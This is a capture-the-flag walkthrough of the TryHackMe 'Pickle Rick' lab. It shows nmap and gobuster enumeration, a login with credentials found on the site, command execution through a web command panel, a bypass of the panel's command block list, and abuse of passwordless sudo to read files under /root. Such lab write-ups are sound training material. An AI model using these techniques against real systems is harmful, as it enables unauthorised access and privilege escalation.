# [Pickle Rick](https://tryhackme.com/room/picklerick)

## Enumeration

We start with an `nmap` scan of all ports:

```
nmap $IP -p- -T5 --verbose
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

I use my web browser to see what's being served on port 80.

The page source reveals an HTML comment with a username: 'R1ckRul3s'.

Further enumeration:

```
gobuster dir -u $IP -w ~/.local/share/wordlists/dirb/common.txt -r
```

```
.htaccess            (Status: 403) [Size: 278]
.htpasswd            (Status: 403) [Size: 278]
.hta                 (Status: 403) [Size: 278]
assets               (Status: 200) [Size: 2192]
index.html           (Status: 200) [Size: 1062]
robots.txt           (Status: 200) [Size: 17]
server-status        (Status: 403) [Size: 278]
```

We've already seen `index.html`. Taking a look at `robots.txt`, there is a string that appears to be something that Rick might say. This might be a password.

`assets` doesn't contain anything relevant.

Let's do a more comprehensive search:

```
gobuster dir -u $IP -w ~/.local/share/wordlists/dirb/common.txt -X ~/.local/share/wordlists/dirb/extensions_common.txt -b 403,404 -r
```

```
assets               (Status: 200) [Size: 2192]
denied.php           (Status: 200) [Size: 882]
index.html           (Status: 200) [Size: 1062]
index.html           (Status: 200) [Size: 1062]
login.php            (Status: 200) [Size: 882]
portal.php           (Status: 200) [Size: 882]
robots.txt           (Status: 200) [Size: 17]
robots.txt           (Status: 200) [Size: 17]
```

This is better. We've already seen `index.html` and `robots.txt`.

It appears `denied.php` redirects to `login.php`. `portal.php` also redirects to `login.php`. Let's see what we can do on the login page.

We're presented with a regular login form. Let's try the username 'R1ckRul3s' and the string from `robots.txt` as the password.

That worked. We're now at `portal.php`, on a page with a 'command panel' and a nav bar.

Viewing the page source, we can see a comment with this string: 'Vm1wR1UxTnRWa2RUV0d4VFlrZFNjRlV3V2t0alJsWnlWbXQwVkUxV1duaFZNakExVkcxS1NHVkliRmhoTVhCb1ZsWmFWMVpWTVVWaGVqQT0==' which appears to be a Base64 string. We can decode it using CyberChef.

I attempt to decode it as Base64, and the result is another Base64 string. This happens a few times, and I repeatedly decode until I reach this string: 'rabbit hole'.

I try to execute 'rabbit hole' as a command, but nothing happens (except that an empty box appears). Maybe it is a red herring.

All other links on the nav bar redirect me to `denied.php`. I should mess around with the control panel now.

After some messing around, I try the following command:

```
echo hi
```

We get some output:

```
hi
```

...implying that this might be a shell. Let's try a few more commands:

```
ls -al
```

```
total 40
drwxr-xr-x 3 root   root   4096 Feb 10  2019 .
drwxr-xr-x 3 root   root   4096 Feb 10  2019 ..
-rwxr-xr-x 1 ubuntu ubuntu   17 Feb 10  2019 Sup3rS3cretPickl3Ingred.txt
drwxrwxr-x 2 ubuntu ubuntu 4096 Feb 10  2019 assets
-rwxr-xr-x 1 ubuntu ubuntu   54 Feb 10  2019 clue.txt
-rwxr-xr-x 1 ubuntu ubuntu 1105 Feb 10  2019 denied.php
-rwxrwxrwx 1 ubuntu ubuntu 1062 Feb 10  2019 index.html
-rwxr-xr-x 1 ubuntu ubuntu 1438 Feb 10  2019 login.php
-rwxr-xr-x 1 ubuntu ubuntu 2044 Feb 10  2019 portal.php
-rwxr-xr-x 1 ubuntu ubuntu   17 Feb 10  2019 robots.txt
```

```
cat Sup3rS3cretPickl3Ingred.txt
```

```
Command disabled to make it hard for future PICKLEEEE RICCCKKKK.
```

We get the same if I try `cat` on any other file.

Let's keep going:

```
sudo -l
```

```
Matching Defaults entries for www-data on ip-10-113-145-140:
env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on ip-10-113-145-140:
(ALL) NOPASSWD: ALL
```

```
ls -al /home
```

```
total 16
drwxr-xr-x  4 root   root   4096 Feb 10  2019 .
drwxr-xr-x 24 root   root   4096 Jul 18 23:41 ..
drwxrwxrwx  2 root   root   4096 Feb 10  2019 rick
drwxr-xr-x  5 ubuntu ubuntu 4096 Jul 11  2024 ubuntu
```

```
ls -al /home/rick
```

```
total 12
drwxrwxrwx 2 root root 4096 Feb 10  2019 .
drwxr-xr-x 4 root root 4096 Feb 10  2019 ..
-rwxrwxrwx 1 root root   13 Feb 10  2019 second ingredients
```

```
ls -al /home/ubuntu
```

```
total 44
drwxr-xr-x 5 ubuntu ubuntu 4096 Jul 11  2024 .
drwxr-xr-x 4 root   root   4096 Feb 10  2019 ..
-rw------- 1 ubuntu ubuntu  769 Jul 11  2024 .bash_history
-rw-r--r-- 1 ubuntu ubuntu  220 Aug 31  2015 .bash_logout
-rw-r--r-- 1 ubuntu ubuntu 3771 Aug 31  2015 .bashrc
drwx------ 3 ubuntu ubuntu 4096 Jul 11  2024 .cache
drwx------ 3 ubuntu ubuntu 4096 Jul 11  2024 .gnupg
-rw-r--r-- 1 ubuntu ubuntu  655 May 16  2017 .profile
drwx------ 2 ubuntu ubuntu 4096 Feb 10  2019 .ssh
-rw-r--r-- 1 ubuntu ubuntu    0 Feb 10  2019 .sudo_as_admin_successful
-rw------- 1 ubuntu ubuntu 4267 Feb 10  2019 .viminfo
```

We've found what look to be the first and second flags, as well as a 'clue' in `clue.txt`. I try to `mv` these files into the `assets` folder, but this does not work. I try to do so with `sudo`, and it succeeds.

This way, I am able to view the first two flags, and a clue: 'Look around the file system for the other ingredient.' I expect this clue was for the second ingredient.

We still have to find 'the last and final ingredient'. It is two five-letter words.

At this point, we might as well look through `login.php` and `portal.php`. There indeed are no other acceptable login credentials. In the 'command panel' the specific disallowed commands are:

```
// Cant use cat
$cmds = array("cat", "head", "more", "tail", "nano", "vim", "vi");
```

I suppose that `less` is allowed. This means that I can view files more conveniently.

Let's take a look inside `/root`. We will have to use `sudo`:

```
sudo ls -al /root
```

```
total 36
drwx------  4 root root 4096 Jul 11  2024 .
drwxr-xr-x 23 root root 4096 Jul 19 00:31 ..
-rw-------  1 root root  168 Jul 11  2024 .bash_history
-rw-r--r--  1 root root 3106 Oct 22  2015 .bashrc
-rw-r--r--  1 root root  161 Jan  2  2024 .profile
drwx------  2 root root 4096 Feb 10  2019 .ssh
-rw-------  1 root root  702 Jul 11  2024 .viminfo
-rw-r--r--  1 root root   29 Feb 10  2019 3rd.txt
drwxr-xr-x  4 root root 4096 Jul 11  2024 snap
```

```
sudo less /root/3rd.txt
```

Inside is the third and final flag.
